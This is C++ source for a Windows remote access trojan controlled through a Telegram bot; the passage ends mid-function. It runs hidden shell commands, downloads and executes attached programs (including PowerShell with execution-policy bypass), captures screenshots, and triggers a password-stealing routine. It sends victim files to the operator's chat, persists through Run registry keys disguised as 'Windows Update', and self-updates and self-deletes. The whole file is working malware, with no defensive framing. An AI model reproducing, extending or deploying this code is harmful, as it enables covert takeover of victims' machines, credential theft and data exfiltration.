#include "rat.h"
#include "screenshot.h"
#include "minijson.h"
#include "stealpass.h"
#include "../net/http.h"
#include "../net/multipart.h"
#include "../config.h"
#include "../utils/str.h"
#include <windows.h>
#include <tlhelp32.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>

namespace fs = std::filesystem;

namespace {
// Poll corto (HttpGet corta a los ~25s): timeout=15 + pausa entre polls.
const long long kPollTimeout = 15;
const DWORD kPollIdleMs = 1500;
const DWORD kFailSleepMs = 5000;
const DWORD kHbMs = 600000;
const size_t kMsgMax = 4000;
const size_t kFileMax = 20 * 1024 * 1024;  // limite descarga Bot API
const DWORD kExecMs = 60000;
const char* kBoundary = "----SparkBoundaryRAT1234";

std::string RLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}
std::string RTrim(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && (unsigned char)s[a] <= 0x20) a++;
    while (b > a && (unsigned char)s[b - 1] <= 0x20) b--;
    return s.substr(a, b - a);
}
std::string RSafe(std::string s) {
    for (auto& c : s) {
        bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
        if (!ok) c = '_';
    }
    if (s.empty()) s = "_";
    if (s.size() > 64) s.resize(64);
    return s;
}
std::string Api(const std::string& method) {
    return "https://api.telegram.org/bot" + TG_TOKEN + "/" + method;
}

// Consola Windows habla OEM (cp850/437), Telegram exige UTF-8.
// Convierte; si falla devuelve el original.
std::string OemToUtf8(const std::string& s) {
    if (s.empty()) return s;
    int n = MultiByteToWideChar(CP_OEMCP, 0, s.c_str(), (int)s.size(), nullptr, 0);
    if (n <= 0) return s;
    std::wstring w(n, 0);
    if (!MultiByteToWideChar(CP_OEMCP, 0, s.c_str(), (int)s.size(), w.data(), n)) return s;
    std::string o = WideToUtf8(w);
    return o.empty() ? s : o;
}

// Deja UTF-8 valido: secuencias rotas -> '?'. No-op si ya es valido.
std::string SanitizeUtf8(const std::string& s) {
    std::string o;
    o.reserve(s.size());
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = (unsigned char)s[i];
        size_t need = 0;
        if (c < 0x80) { o += (char)c; i++; continue; }
        else if ((c & 0xE0) == 0xC0) need = 1;
        else if ((c & 0xF0) == 0xE0) need = 2;
        else if ((c & 0xF8) == 0xF0) need = 3;
        else { o += '?'; i++; continue; }
        if (i + need >= s.size()) { o += '?'; break; }
        bool ok = true;
        for (size_t k = 1; k <= need; k++)
            if ((((unsigned char)s[i + k]) & 0xC0) != 0x80) { ok = false; break; }
        if (!ok) { o += '?'; i++; continue; }
        o.append(s, i, need + 1);
        i += need + 1;
    }
    return o;
}

bool RSender(const std::string& text) {
    for (auto& c : Chunk(text, kMsgMax)) {
        std::string body = "{\"chat_id\":\"" + JsonEscape(TG_CHAT) + "\",\"text\":\"" +
                           JsonEscape(c) + "\"}";
        std::string resp;
        if (HttpPostJson(Utf8ToWide(Api("sendMessage")), body, resp)) {
            Sleep(1200);
            continue;
        }
        // Fallo (p.ej. 400 por UTF-8 invalido): reintenta con texto saneado
        // para que el operador vea algo en vez de silencio.
        std::string clean = SanitizeUtf8(c);
        std::string body2 = "{\"chat_id\":\"" + JsonEscape(TG_CHAT) + "\",\"text\":\"" +
                            JsonEscape(clean) + "\"}";
        std::string resp2;
        if (!HttpPostJson(Utf8ToWide(Api("sendMessage")), body2, resp2)) return false;
        Sleep(1200);
    }
    return true;
}
bool RPhoto(const std::vector<uint8_t>& png, const std::string& caption) {
    std::vector<uint8_t> body;
    MpAddText(body, kBoundary, "chat_id", TG_CHAT);
    if (!caption.empty()) MpAddText(body, kBoundary, "caption", caption);
    MpAddFile(body, kBoundary, "photo", "shot.png", "image/png",
              png.empty() ? nullptr : png.data(), png.size());
    MpEnd(body, kBoundary);
    std::string resp;
    bool ok = HttpPostMultipart(Utf8ToWide(Api("sendPhoto")), body, kBoundary, resp);
    Sleep(1200);
    return ok;
}

bool RDoc(const std::vector<uint8_t>& data, const std::string& fname, const std::string& caption) {
    std::vector<uint8_t> body;
    MpAddText(body, kBoundary, "chat_id", TG_CHAT);
    if (!caption.empty()) MpAddText(body, kBoundary, "caption", caption);
    MpAddFile(body, kBoundary, "document", fname, "application/octet-stream",
              data.empty() ? nullptr : data.data(), data.size());
    MpEnd(body, kBoundary);
    std::string resp;
    bool ok = HttpPostMultipart(Utf8ToWide(Api("sendDocument")), body, kBoundary, resp);
    Sleep(1200);
    return ok;
}

// Descarga un adjunto del mensaje via getFile. Devuelve bytes + nombre.
bool RFetchAttached(const std::string& fileId, size_t maxSize,
                    std::string& outBytes, std::string& outName,
                    const std::string& fallbackName, std::string& err) {
    outBytes.clear();
    outName.clear();
    err.clear();
    std::string gresp;
    std::string gurl = Api("getFile") + "?file_id=" + fileId;
    if (!HttpGet(Utf8ToWide(gurl), gresp)) { err = "getFile error"; return false; }
    J gr;
    std::string fpath;
    if (JParse(gresp, gr) && gr.t == 6) {
        const J* r = JGet(gr, "result");
        if (r && r->t == 6) {
            const J* fp = JGet(*r, "file_path");
            if (fp && fp->t == 4) fpath = fp->s;
        }
    }
    if (fpath.empty() || fpath.size() > 256) { err = "getFile sin path"; return false; }
    std::string dl;
    if (!HttpGet(Utf8ToWide("https://api.telegram.org/file/bot" + TG_TOKEN + "/" + fpath), dl) || dl.empty()) {
        err = "descarga error";
        return false;
    }
    if (dl.size() > maxSize) { err = "fichero muy grande (>" + std::to_string(maxSize / 1048576) + "MB)"; return false; }
    outBytes = std::move(dl);
    outName = RSafe(fallbackName);
    return true;
}

std::string RStripQuotes(const std::string& s) {
    std::string t = RTrim(s);
    if (t.size() >= 2 && t.front() == '"' && t.back() == '"')
        t = t.substr(1, t.size() - 2);
    return RTrim(t);
}

std::string RListProcs() {
    std::string r;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return "snapshot error " + std::to_string((long long)GetLastError());
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    long total = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            total++;
            std::string name = WideToUtf8(std::wstring(pe.szExeFile));
            r += std::to_string((long long)pe.th32ProcessID) + " " + name + "\n";
            if (r.size() > 3200) { r += "...[truncated]"; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    if (r.empty()) return "sin procesos (total=0)";
    return "procs=" + std::to_string(total) + "\n" + r;
}

std::string RKillPid(const std::string& arg) {
    std::string t = RTrim(arg);
    if (t.empty()) return "uso: /kill <target> <pid>";
    char* end = nullptr;
    long pid = strtol(t.c_str(), &end, 10);
    if (end == t.c_str() || pid <= 0 || pid > 4194304) return "pid invalido: " + t;
    HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, (DWORD)pid);
    if (!h) return "open error " + std::to_string((long long)GetLastError());
    BOOL ok = TerminateProcess(h, 1);
    DWORD e = GetLastError();
    CloseHandle(h);
    if (ok) return "killed pid=" + std::to_string(pid);
    return "kill error " + std::to_string((long long)e);
}

std::string RPersistInfo(bool fix) {
    std::string dest = RatPersistPath();
    std::string r;
    DWORD at = GetFileAttributesW(Utf8ToWide(dest).c_str());
    bool exists = (at != INVALID_FILE_ATTRIBUTES && !(at & FILE_ATTRIBUTE_DIRECTORY));
    r += "dest=" + dest + "\n";
    r += std::string("file=") + (exists ? "present" : "missing") + "\n";
    HKEY h = nullptr;
    std::string cur;
    bool keyOk = false;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0,
            KEY_QUERY_VALUE, &h) == ERROR_SUCCESS) {
        wchar_t b[1024];
        DWORD cb = sizeof(b), t = 0;
        if (RegQueryValueExW(h, L"Windows Update", nullptr, &t, (LPBYTE)b, &cb) == ERROR_SUCCESS &&
            (t == REG_SZ || t == REG_EXPAND_SZ)) {
            cur = WideToUtf8(std::wstring(b, cb / 2));
            // recorta trailing NUL
            size_t z = cur.find((char)0);
            if (z != std::string::npos) cur.resize(z);
        }
        RegCloseKey(h);
    }
    // compara case-insensitive con comillas esperadas
    std::string want = "\"" + dest + "\"";
    std::string cl = RLower(cur), wl = RLower(want);
    keyOk = (!cur.empty() && cl == wl);
    r += "run=" + std::string(cur.empty() ? "(missing)" : cur) + "\n";
    r += std::string("run_ok=") + (keyOk ? "yes" : "no") + "\n";
    if (fix && (!exists || !keyOk)) {
        InstallRatPersistence();
        r += "fixed=reinstalled\n";
    }
    // --- lado DLL (rundll32) ---
    std::string ddest = RatDllPersistPath();
    DWORD dat = GetFileAttributesW(Utf8ToWide(ddest).c_str());
    bool dexists = (dat != INVALID_FILE_ATTRIBUTES && !(dat & FILE_ATTRIBUTE_DIRECTORY));
    std::string dcur;
    HKEY h2 = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0,
            KEY_QUERY_VALUE, &h2) == ERROR_SUCCESS) {
        wchar_t b[1024];
        DWORD cb = sizeof(b), t = 0;
        if (RegQueryValueExW(h2, L"Windows Update Service", nullptr, &t, (LPBYTE)b, &cb) == ERROR_SUCCESS &&
            (t == REG_SZ || t == REG_EXPAND_SZ)) {
            dcur = WideToUtf8(std::wstring(b, cb / 2));
            size_t z = dcur.find((char)0);
            if (z != std::string::npos) dcur.resize(z);
        }
        RegCloseKey(h2);
    }
    std::string dwant = "rundll32.exe \"" + ddest + "\",Run";
    bool dkeyOk = (!dcur.empty() && RLower(dcur) == RLower(dwant));
    r += "dll_dest=" + ddest + "\n";
    r += std::string("dll_file=") + (dexists ? "present" : "missing") + "\n";
    r += "dll_run=" + std::string(dcur.empty() ? "(missing)" : dcur) + "\n";
    r += std::string("dll_run_ok=") + (dkeyOk ? "yes" : "no") + "\n";
    if (fix && (!dexists || !dkeyOk)) {
        InstallRatDllPersistence();
        r += "dll_fixed=reinstalled\n";
    }
    return r;
}

struct RUpdate {
    long long id = -1;
    long long date = 0;
    std::string chat;
    std::string text;
    std::string fileId;
    std::string fileName;
    long long fileSize = -1;
};

bool ParseUpdates(const std::string& resp, std::vector<RUpdate>& out) {
    out.clear();
    J root;
    if (!JParse(resp, root) || root.t != 6) return false;
    const J* res = JGet(root, "result");
    if (!res || res->t != 5) return false;
    for (auto& it : res->a) {
        if (it.t != 6) continue;
        RUpdate u;
        const J* uid = JGet(it, "update_id");
        if (!uid || uid->t != 3) continue;
        u.id = (long long)uid->n;
        const J* m = JGet(it, "message");
        if (!m || m->t != 6) { out.push_back(u); continue; }  // avanza offset igual
        const J* ch = JGet(*m, "chat");
        if (ch && ch->t == 6) {
            const J* cid = JGet(*ch, "id");
            if (cid && cid->t == 3) u.chat = std::to_string((long long)cid->n);
        }
        const J* d = JGet(*m, "date");
        if (d && d->t == 3) u.date = (long long)d->n;
        const J* tx = JGet(*m, "text");
        if (tx && tx->t == 4) u.text = tx->s;
        const J* cap = JGet(*m, "caption");
        if (u.text.empty() && cap && cap->t == 4) u.text = cap->s;
        const J* doc = JGet(*m, "document");
        if (doc && doc->t == 6) {
            const J* fid = JGet(*doc, "file_id");
            if (fid && fid->t == 4) u.fileId = fid->s;
            const J* fn = JGet(*doc, "file_name");
            if (fn && fn->t == 4) u.fileName = fn->s;
            const J* fs = JGet(*doc, "file_size");
            if (fs && fs->t == 3) u.fileSize = (long long)fs->n;
        }
        out.push_back(u);
    }
    return true;
}

struct RCtx {
    std::string user;   // original
    std::string host;   // original
    std::string ulow;
    std::string hlow;
    std::string curDir;  // cwd pegajoso para /shell y /execute
    long long offset = 0;
    long long bootDate = 0;  // anti-replay: ignora mensajes mas viejos
};

bool IsMine(RCtx& c, const std::string& target) {
    std::string t = RLower(RTrim(target));
    if (t.empty()) return false;
    if (t == "all") return true;
    if (t == c.ulow || t == c.hlow) return true;
    if (t == c.ulow + "@" + c.hlow) return true;
    return false;
}

// Ejecuta un binario/comando oculto capturando stdout (tope 64KB). Devuelve
// texto de reporte. Espera hasta kExecMs; si sigue vivo lo deja corriendo.
std::string RunHidden(const std::string& cmdline, bool* timedOut) {
    if (timedOut) *timedOut = false;
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    HANDLE hr = nullptr, hw = nullptr;
    std::string out;
    if (!CreatePipe(&hr, &hw, &sa, 0)) return "pipe error";
    SetHandleInformation(hr, HANDLE_FLAG_INHERIT, 0);
    PROCESS_INFORMATION pi{};
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hw;
    si.hStdError = hw;
    si.hStdInput = nullptr;
    std::wstring wcmd = Utf8ToWide(cmdline);
    std::vector<wchar_t> buf(wcmd.begin(), wcmd.end());
    buf.push_back(0);
    BOOL ok = CreateProcessW(nullptr, buf.data(), nullptr, nullptr, TRUE,
                             CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    CloseHandle(hw);
    if (!ok) {
        CloseHandle(hr);
        return "exec error " + std::to_string((long long)GetLastError());
    }
    DWORD wr = WaitForSingleObject(pi.hProcess, kExecMs);
    // drena lo disponible
    for (;;) {
        DWORD av = 0;
        if (!PeekNamedPipe(hr, nullptr, 0, nullptr, &av, nullptr) || av == 0) break;
        char tmp[4096];
        DWORD rd = 0;
        if (!ReadFile(hr, tmp, (DWORD)sizeof(tmp) < av ? (DWORD)sizeof(tmp) : av, &rd, nullptr) || rd == 0) break;
        if (out.size() < 65536) out.append(tmp, tmp + rd);
        if (out.size() >= 65536) break;
    }
    DWORD code = 0;
    GetExitCodeProcess(pi.hProcess, &code);
    DWORD pid = pi.dwProcessId;
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(hr);
    if (wr == WAIT_TIMEOUT) {
        if (timedOut) *timedOut = true;
        return "running pid=" + std::to_string((long long)pid);
    }
    std::string r = "exit=" + std::to_string((long long)code);
    if (!out.empty()) {
        out = OemToUtf8(out);  // cmd habla OEM, Telegram exige UTF-8
        r += "\n" + RTrim(TruncUtf8(out, 3000));
    }
    return r;
}

// ---- cwd pegajoso: cada /shell abre un cmd nuevo, asi el cd persiste ----
static bool IsCdCmd(const std::string& verb) {
    std::string t = RLower(verb);
    if (t == "cd" || t == "chdir") return true;
    if (t.rfind("cd..", 0) == 0 || t.rfind("cd\\", 0) == 0 || t.rfind("cd/", 0) == 0) return true;
    if (t.size() == 2 && t[1] == ':' && t[0] >= 'a' && t[0] <= 'z') return true;  // "D:"
    return false;
}
// Resuelve el argumento de cd contra base. Vacío => false (mostrar actual).
// Verifica que el destino exista y sea directorio.
static bool ResolveCd(const std::string& base, const std::string& arg, std::string& outAbs) {
    outAbs.clear();
    std::string a = RTrim(arg);
    if (a.size() >= 2 && a.front() == '"' && a.back() == '"') a = a.substr(1, a.size() - 2);
    if (a.empty()) return false;
    std::string cand;
    if (a.size() >= 2 && a[1] == ':' &&
        ((a[0] >= 'A' && a[0] <= 'Z') || (a[0] >= 'a' && a[0] <= 'z'))) {
        if (a.size() == 2) cand = a + "\\";  // "D:" -> "D:\"
        else cand = a;
    } else if (a[0] == '\\' || a[0] == '/') {
        std::string drive = (base.size() >= 2 && base[1] == ':') ? base.substr(0, 2) : "C:";
        cand = (a.size() >= 2 && (a[1] == '\\' || a[1] == '/')) ? a : drive + a;
    } else if (a == ".." || a == "../" || a == "..\\") {
        cand = (base.empty() ? "C:\\" : base) + "\\..";
    } else {
        cand = base.empty() ? a : (base + "\\" + a);
    }
    wchar_t full[MAX_PATH];
    DWORD n = GetFullPathNameW(Utf8ToWide(cand).c_str(), MAX_PATH, full, nullptr);
    if (!n || n >= MAX_PATH) return false;
    DWORD at = GetFileAttributesW(full);
    if (at == INVALID_FILE_ATTRIBUTES || !(at & FILE_ATTRIBUTE_DIRECTORY)) return false;
    outAbs = WideToUtf8(std::wstring(full, n));
    while (outAbs.size() > 3 && (outAbs.back() == '\\' || outAbs.back() == '/')) outAbs.pop_back();
    return true;
}
static std::string ProcCwd() {
    wchar_t b[MAX_PATH];
    DWORD n = GetCurrentDirectoryW(MAX_PATH, b);
    if (!n || n >= MAX_PATH) return "C:\\";
    return WideToUtf8(std::wstring(b, n));
}

std::string TempDir() {    wchar_t b[MAX_PATH];
    DWORD n = GetTempPathW(MAX_PATH, b);
    if (!n || n >= MAX_PATH) {
        std::string appdata;
        wchar_t e[32767];
        DWORD m = GetEnvironmentVariableW(L"APPDATA", e, 32767);
        if (m && m < 32767) appdata = WideToUtf8(std::wstring(e, m));
        return appdata.empty() ? "C:\\Windows\\Temp\\" : appdata + "\\";
    }
    return WideToUtf8(std::wstring(b, n));
}

void HandleUpdate(RCtx& c, const RUpdate& u) {
    if (u.chat != TG_CHAT) return;  // solo el chat del operador
    std::string text = RTrim(u.text);
    if (text.empty() || text[0] != '/') return;
    // /cmd resto...
    size_t sp = text.find_first_of(" \t");
    std::string cmd = RLower(sp == std::string::npos ? text.substr(1) : text.substr(1, sp - 1));
    std::string rest = sp == std::string::npos ? "" : RTrim(text.substr(sp + 1));
    // /cmd@botname -> recorta sufijo
    size_t at = cmd.find('@');
    if (at != std::string::npos) cmd = cmd.substr(0, at);
    std::string id = c.user + "@" + c.host;

    if (cmd == "list") {
        RSender("\xF0\x9F\x9F\xA2 " + id + " online");
        return;
    }
    if (cmd == "help") {
        RSender(std::string("\xF0\x9F\x9F\xA2 ") + id + " cmds:\n"
            "/list\n"
            "/help\n"
            "/shell <t> <cmd>\n"
            "/execute <t> [args] +exe adjunto\n"
            "/steal <t>\n"
            "/download <t> <remote_path>\n"
            "/upload <t> [dest] +fichero adjunto\n"
            "/shot <t>\n"
            "/ps <t> | /kill <t> <pid>\n"
            "/persist <t> [fix]\n"
            "/update <t> +exe adjunto\n"
            "/uninstall <t>");
        return;
    }
    // resto de comandos: /cmd target args...
    size_t sp2 = rest.find_first_of(" \t");
    std::string target = sp2 == std::string::npos ? rest : rest.substr(0, sp2);
    std::string args = sp2 == std::string::npos ? "" : RTrim(rest.substr(sp2 + 1));
    if (!IsMine(c, target)) return;

    if (cmd == "shell") {
        if (args.empty()) { RSender(id + ": uso /shell " + target + " <comando>"); return; }
        size_t vsp = args.find_first_of(" \t");
        std::string verb = vsp == std::string::npos ? args : args.substr(0, vsp);
        std::string vargs = vsp == std::string::npos ? "" : RTrim(args.substr(vsp + 1));
        if (IsCdCmd(verb)) {
            std::string cdArg = verb;
            std::string vl = RLower(verb);
            if (vl == "cd" || vl == "chdir") cdArg = vargs;
            else if (vl.size() > 2 && vl[0] == 'c' && vl[1] == 'd')
                cdArg = verb.substr(2) + (vargs.empty() ? "" : " " + vargs);
            if (RTrim(cdArg).empty()) {
                RSender("\xF0\x9F\x93\x81 " + id + "\n" +
                        (c.curDir.empty() ? ProcCwd() : c.curDir));
                return;
            }
            std::string base = c.curDir.empty() ? ProcCwd() : c.curDir;
            std::string abs;
            if (ResolveCd(base, cdArg, abs)) {
                c.curDir = abs;
                RSender("\xF0\x9F\x93\x81 " + id + "\n" + abs);
            } else {
                RSender(id + ": no existe: " + RTrim(cdArg));
            }
            return;
        }
        std::string pre;
        if (!c.curDir.empty()) pre = "cd /d \"" + c.curDir + "\" && ";
        bool to = false;
        std::string r = RunHidden("cmd.exe /c " + pre + args, &to);
        std::string hdr = (to ? "\xE2\x8F\xB3 " : "\xE2\x9C\x85 ") + id + " shell";
        if (!c.curDir.empty()) hdr += " [" + c.curDir + "]";
        RSender(hdr + "\n" + TruncUtf8(r, 3400));
    } else if (cmd == "execute") {
        if (u.fileId.empty()) { RSender(id + ": /execute necesita el exe adjunto"); return; }
        if (u.fileSize >= 0 && (size_t)u.fileSize > kFileMax) {
            RSender(id + ": fichero muy grande (>20MB)");
            return;
        }
        // getFile -> file_path
        std::string gresp;
        std::string gurl = Api("getFile") + "?file_id=" + u.fileId;
        // file_id va en query: caracteres [A-Za-z0-9_-], seguro sin encode
        if (!HttpGet(Utf8ToWide(gurl), gresp)) { RSender(id + ": getFile error"); return; }
        J gr;
        std::string fpath;
        if (JParse(gresp, gr) && gr.t == 6) {
            const J* r = JGet(gr, "result");
            if (r && r->t == 6) {
                const J* fp = JGet(*r, "file_path");
                if (fp && fp->t == 4) fpath = fp->s;
            }
        }
        if (fpath.empty() || fpath.size() > 256) { RSender(id + ": getFile sin path"); return; }
        std::string dl;
        if (!HttpGet(Utf8ToWide("https://api.telegram.org/file/bot" + TG_TOKEN + "/" + fpath), dl) || dl.empty()) {
            RSender(id + ": descarga error");
            return;
        }
        if (dl.size() > kFileMax) { RSender(id + ": fichero muy grande (>20MB)"); return; }
        std::string fn = RSafe(u.fileName.empty() ? std::string("payload.exe") : u.fileName);
        std::string full = TempDir() + "rx_" + fn;
        {
            std::ofstream f(full, std::ios::binary | std::ios::trunc);
            if (!f) { RSender(id + ": no puedo escribir temp"); return; }
            f.write(dl.data(), (std::streamsize)dl.size());
        }
        std::string fl = RLower(fn);
        std::string run;
        if (fl.size() >= 4 && fl.compare(fl.size() - 4, 4, ".bat") == 0)
            run = "cmd.exe /c \"" + full + "\" " + args;
        else if (fl.size() >= 4 && fl.compare(fl.size() - 4, 4, ".cmd") == 0)
            run = "cmd.exe /c \"" + full + "\" " + args;
        else if (fl.size() >= 4 && fl.compare(fl.size() - 4, 4, ".ps1") == 0)
            run = "powershell -NoProfile -ExecutionPolicy Bypass -File \"" + full + "\" " + args;
        else
            run = "\"" + full + "\" " + args;
        if (!c.curDir.empty()) run = "cmd.exe /c cd /d \"" + c.curDir + "\" && " + run;
        bool to = false;
        std::string r = RunHidden(RTrim(run), &to);
        std::string hdr = (to ? "\xE2\x8F\xB3 " : "\xE2\x9C\x85 ") + id + " exec " + fn;
        if (!c.curDir.empty()) hdr += " [" + c.curDir + "]";
        RSender(hdr + "\n" + TruncUtf8(r, 3000));
    } else if (cmd == "shot") {
        std::vector<Shot> shots = CaptureScreens();
        if (shots.empty()) { RSender(id + ": sin pantalla"); return; }
        RPhoto(shots[0].png, id + " shot");
    } else if (cmd == "steal") {
        RSender("\xE2\x8F\xB3 " + id + " steal start");
        try {
            RunStealPassAndExfil();
            RSender("\xE2\x9C\x85 " + id + " steal done");
        } catch (...) {
            RSender(id + ": steal error");
        }
    } else if (cmd == "download") {
        std::string path = RStripQuotes(args);
        if (path.empty()) { RSender(id + ": uso /download " + target + " <remote_path>"); return; }
        std::error_code ec;
        if (!fs::is_regular_file(path, ec)) { RSender(id + ": no existe: " + path); return; }
        auto sz = fs::file_size(path, ec);
        if (ec) { RSender(id + ": stat error"); return; }
        const size_t kUpMax = 45 * 1024 * 1024;
        if (sz == 0 || sz > kUpMax) { RSender(id + ": tamano invalido (" + std::to_string((long long)sz) + ")"); return; }
        std::ifstream f(path, std::ios::binary);
        if (!f) { RSender(id + ": no puedo leer"); return; }
        std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
        if (b.empty()) { RSender(id + ": vacio"); return; }
        std::string base = path;
        size_t p1 = base.find_last_of("\\/");
        if (p1 != std::string::npos) base = base.substr(p1 + 1);
        if (base.empty()) base = "file.bin";
        std::vector<uint8_t> vb(b.begin(), b.end());
        if (RDoc(vb, RSafe(base), id + " " + path))
            RSender("\xE2\x9C\x85 " + id + " download ok (" + std::to_string((long long)b.size()) + "B)");
        else
            RSender(id + ": upload error");
    } else if (cmd == "upload") {
        if (u.fileId.empty()) { RSender(id + ": /upload necesita fichero adjunto"); return; }
        std::string dl, fn;
        std::string err;
        std::string want = u.fileName.empty() ? std::string("payload.bin") : u.fileName;
        if (!RFetchAttached(u.fileId, kFileMax, dl, fn, want, err)) {
            RSender(id + ": " + err);
            return;
        }
        std::string dest;
        std::string darg = RStripQuotes(args);
        if (darg.empty()) {
            dest = TempDir() + "rx_" + fn;
        } else if (!darg.empty() && (darg.back() == '\\' || darg.back() == '/')) {
            std::error_code ec;
            fs::create_directories(darg, ec);
            dest = darg + fn;
        } else {
            std::error_code ec;
            if (fs::is_directory(darg, ec)) {
                dest = darg;
                if (!dest.empty() && dest.back() != '\\' && dest.back() != '/') dest += "\\";
                dest += fn;
            } else {
                // ruta completa: crea el padre
                try {
                    fs::path pp(dest = darg);
                    if (pp.has_parent_path()) {
                        std::error_code ec2;
                        fs::create_directories(pp.parent_path(), ec2);
                    }
                } catch (...) { dest = darg; }
            }
        }
        {
            std::ofstream f(dest, std::ios::binary | std::ios::trunc);
            if (!f) { RSender(id + ": no puedo escribir: " + dest); return; }
            f.write(dl.data(), (std::streamsize)dl.size());
        }
        RSender("\xE2\x9C\x85 " + id + " upload ok: " + dest + " (" + std::to_string((long long)dl.size()) + "B)");
    } else if (cmd == "ps") {
        RSender("\xF0\x9F\x93\x8B " + id + " ps\n" + TruncUtf8(RListProcs(), 3400));
    } else if (cmd == "kill") {
        RSender("\xE2\x9C\x85 " + id + " " + RKillPid(args));
    } else if (cmd == "persist") {
        bool fix = (RLower(RTrim(args)) == "fix");
        RSender("\xF0\x9F\x9B\xA1 " + id + " persist\n" + TruncUtf8(RPersistInfo(fix), 3400));
    } else if (cmd == "update") {
        if (u.fileId.empty()) { RSender(id + ": /update necesita el exe adjunto"); return; }
        std::string dl, fn;
        std::string err;
        std::string want = u.fileName.empty() ? std::string("update.exe") : u.fileName;
        if (!RFetchAttached(u.fileId, kFileMax, dl, fn, want, err)) {
            RSender(id + ": " + err);
            return;
        }
        if (RatIsDll()) {
            // modo DLL: reemplaza la copia persistente .dll (no el exe)
            std::string dest = RatDllPersistPath();
            try {
                fs::path pp(dest);
                if (pp.has_parent_path()) {
                    std::error_code ec0;
                    fs::create_directories(pp.parent_path(), ec0);
                }
            } catch (...) {}
            std::string tmp = TempDir() + "upd_" + fn;
            {
                std::ofstream f(tmp, std::ios::binary | std::ios::trunc);
                if (!f) { RSender(id + ": no puedo escribir temp"); return; }
                f.write(dl.data(), (std::streamsize)dl.size());
            }
            std::error_code ec;
            fs::copy_file(tmp, dest, fs::copy_options::overwrite_existing, ec);
            if (ec) { RSender(id + ": copy error"); return; }
            InstallRatDllPersistence();
            RSender("\xE2\x9C\x85 " + id + " dll update ok, recarga manual: rundll32 \"" + dest + "\",Run");
            HMODULE hm = RatSelfModule();
            if (hm) FreeLibraryAndExitThread(hm, 0);
            ExitThread(0);
            return;
        }
        std::string dest = RatPersistPath();
        try {
            fs::path pp(dest);
            if (pp.has_parent_path()) {
                std::error_code ec;
                fs::create_directories(pp.parent_path(), ec);
            }
        } catch (...) {}
        std::string tmp = TempDir() + "upd_" + fn;
        {
            std::ofstream f(tmp, std::ios::binary | std::ios::trunc);
            if (!f) { RSender(id + ": no puedo escribir temp"); return; }
            f.write(dl.data(), (std::streamsize)dl.size());
        }
        std::error_code ec;
        fs::copy_file(tmp, dest, fs::copy_options::overwrite_existing, ec);
        if (ec) { RSender(id + ": copy error"); return; }
        RSender("\xE2\x9C\x85 " + id + " update ok, relanzando");
        ReleaseRatInstance();
        std::wstring w = Utf8ToWide("\"" + dest + "\"");
        std::vector<wchar_t> b(w.begin(), w.end());
        b.push_back(0);
        PROCESS_INFORMATION pi{};
        STARTUPINFOW si{};
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        if (CreateProcessW(nullptr, b.data(), nullptr, nullptr, FALSE,
                           CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
        ExitProcess(0);
    } else if (cmd == "uninstall") {
        // quita ambas persistencias (exe + dll) y sale
        HKEY h = nullptr;
        if (RegOpenKeyExW(HKEY_CURRENT_USER,
                L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0,
                KEY_SET_VALUE, &h) == ERROR_SUCCESS) {
            RegDeleteValueW(h, L"Windows Update");
            RegDeleteValueW(h, L"Windows Update Service");
            RegCloseKey(h);
        }
        DeleteFileW(Utf8ToWide(RatPersistPath()).c_str());
        DeleteFileW(Utf8ToWide(RatDllPersistPath()).c_str());
        bool isDll = RatIsDll();
        wchar_t self[MAX_PATH];
        DWORD n = GetModuleFileNameW(isDll ? RatSelfModule() : nullptr, self, MAX_PATH);
        std::string selfA = (n && n < MAX_PATH) ? WideToUtf8(std::wstring(self, n)) : "";
        RSender("\xF0\x9F\x91\x8B " + id + " desinstalado");
        if (isDll) {
            // la dll esta bloqueada en memoria: borrado al reiniciar
            if (!selfA.empty())
                MoveFileExW(Utf8ToWide(selfA).c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
            HMODULE hm = RatSelfModule();
            if (hm) FreeLibraryAndExitThread(hm, 0);
            ExitThread(0);
            return;
        }
        if (!selfA.empty()) {
            std::string cmdl = "cmd.exe /c ping -n 3 127.0.0.1 >nul & del \"" + selfA + "\"";
            std::wstring w = Utf8ToWide(cmdl);
            std::vector<wchar_t> b(w.begin(), w.end());
            b.push_back(0);
            PROCESS_INFORMATION pi{};
            STARTUPINFOW si{};
            si.cb = sizeof(si);
            si.dwFlags = STARTF_USESHOWWINDOW;
            si.wShowWindow = SW_HIDE;
            if (CreateProcessW(nullptr, b.data(), nullptr, nullptr, FALSE,
                               CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);
            }
        }
        ExitProcess(0);
    }
}

}  // namespace

static HANDLE gMutex = nullptr;

bool ClaimRatInstance() {
    HANDLE m = CreateMutexW(nullptr, TRUE, L"Global\\Microsoft_Windows_Update_Mutex");
